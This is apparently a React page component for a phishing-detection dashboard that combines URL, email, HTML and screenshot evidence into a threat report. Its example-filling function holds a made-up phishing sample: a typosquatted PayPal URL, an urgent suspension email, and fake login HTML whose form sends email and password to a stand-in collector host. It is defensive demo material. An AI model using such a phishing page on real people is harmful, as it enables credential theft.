import { useState } from 'react'
import { analyzeMultimodal } from '../api'
import { ErrorBox, FusionPanel, ModalityCard, Spinner, UploadZone } from '../components'
import { buttonCls, inputCls } from '../styles'
import type { AnalysisReport } from '../types'
import { useRequest } from '../useRequest'
import { motion } from 'framer-motion'

export default function CombinedPage() {
  const [url, setUrl] = useState('')
  const [save, setSave] = useState(true)
  const [subject, setSubject] = useState('')
  const [body, setBody] = useState('')
  const [html, setHtml] = useState('')
  const [file, setFile] = useState<File | null>(null)
  const [fileError, setFileError] = useState<string | null>(null)
  const req = useRequest<AnalysisReport>()
  const nothing = !url.trim() && !subject.trim() && !body.trim() && !html.trim() && !file

  function fillExample() {
    setUrl('http://paypa1-secure-login.xyz/signin')
    setSubject('Urgent: your account will be suspended')
    setBody('Dear customer, your account will be suspended within 24 hours. Please verify your account and enter your password here.')
    setHtml('<html><head><title>PayPal - Log in</title></head><body><h1>PayPal</h1><form action="http://collector-evil.net/post.php" method="post"><input type="text" name="email"><input type="password" name="password"><button>Log in</button></form></body></html>')
  }

  return (
    <div className="space-y-6">
      {/* Dashboard header */}
      <motion.section variants={{ hidden: { opacity: 0 }, show: { opacity: 1, y: 20 } }} initial="hidden" animate="show" className="flex flex-wrap items-start justify-between gap-4">
        <div>
          <div className="text-xs font-semibold uppercase tracking-[0.2em] text-[#3867F0]">Security Intelligence</div>
          <h1 className="mt-1 text-2xl font-bold tracking-tight text-[#17233C]">Combined Analysis</h1>
          <p className="mt-1.5 max-w-2xl text-sm text-[#718096]">Fuse URL, email, HTML and screenshot evidence into one threat report.</p>
        </div>
        <div className="flex items-center gap-3">
          <a href="/" className="inline-flex items-center gap-2 rounded-xl bg-[#3867F0] px-4 py-2 text-sm font-semibold text-white shadow-md shadow-[#3867F0]/20 transition hover:-translate-y-0.5 hover:shadow-lg">
            <svg className="h-4 w-4" viewBox="0 0 24 24"><path fill="none" stroke="#fff" strokeWidth="2" d="M12 5v14M5 12h14"/></svg>
            Home
          </a>
          <button onClick={() => setSave(!save)} className="rounded-xl border border-slate-200 bg-white px-3 py-2 text-sm text-slate-600 hover:bg-slate-50 transition">Save findings: {save ? 'on' : 'off'}</button>
          <button type="button" onClick={fillExample} className="text-sm font-medium text-[#3867F0] hover:underline">Fill with a made-up example</button>
        </div>
      </motion.section>

      {/* Main analysis form */}
      <form className="rounded-2xl border border-slate-200/80 bg-white p-6 shadow-sm space-y-4" onSubmit={(e) => { e.preventDefault(); void req.run(() => analyzeMultimodal({ url, subject, body, html, screenshot: file, save })) }}>
        <div className="grid gap-4 md:grid-cols-2">
          <div><label className="mb-2 block text-sm font-medium text-[#17233C]">URL</label><input className={inputCls} value={url} onChange={(e) => setUrl(e.target.value)} maxLength={2048} /></div>
          <div><label className="mb-2 block text-sm font-medium text-[#17233C]">Email subject</label><input className={inputCls} value={subject} onChange={(e) => setSubject(e.target.value)} maxLength={998} /></div>
        </div>
        <div><label className="mb-2 block text-sm font-medium text-[#17233C]">Email body</label><textarea className={`${inputCls} h-32`} value={body} onChange={(e) => setBody(e.target.value)} maxLength={200000} /></div>
        <div><label className="mb-2 block text-sm font-medium text-[#17233C]">Page HTML (optional)</label><textarea className={`${inputCls} h-32 font-mono text-xs`} value={html} onChange={(e) => setHtml(e.target.value)} maxLength={500000} /></div>
        <div><label className="mb-2 block text-sm font-medium text-[#17233C]">Screenshot (optional)</label><UploadZone file={file} setFile={setFile} fileError={fileError} setFileError={setFileError} /></div>
        <label className="flex items-center gap-2 text-sm text-slate-600"><input type="checkbox" checked={save} onChange={(e) => setSave(e.target.checked)} /> Save findings to history</label>
        <button className={buttonCls} disabled={req.loading || nothing}>Analyze</button>
      </form>

      <Spinner show={req.loading} />
      <ErrorBox error={req.error} requestId={req.requestId} />
      {req.data && (
        <div className="space-y-4">
          <FusionPanel fusion={req.data.fusion} summary={req.data.summary} action={req.data.recommended_action} />
          <h2 className="text-lg font-semibold text-[#17233C]">Findings by module</h2>
          {req.data.modalities.map((m) => <ModalityCard key={m.modality} r={m} />)}
        </div>
      )}
    </div>
  )
}